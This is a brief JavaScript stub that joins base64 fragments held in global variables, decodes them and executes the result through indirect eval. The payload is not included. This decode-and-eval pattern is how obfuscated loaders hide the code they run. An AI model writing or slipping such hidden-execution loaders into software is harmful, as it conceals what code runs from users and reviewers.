(function(){
  var b64 = __QB0+__QB1+__QB2+__QB3+__QB4;
  var bin = atob(b64);
  var bytes = new Uint8Array(bin.length);
  for (var i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
  var text = new TextDecoder("utf-8").decode(bytes);
  (0, eval)(text);
})();
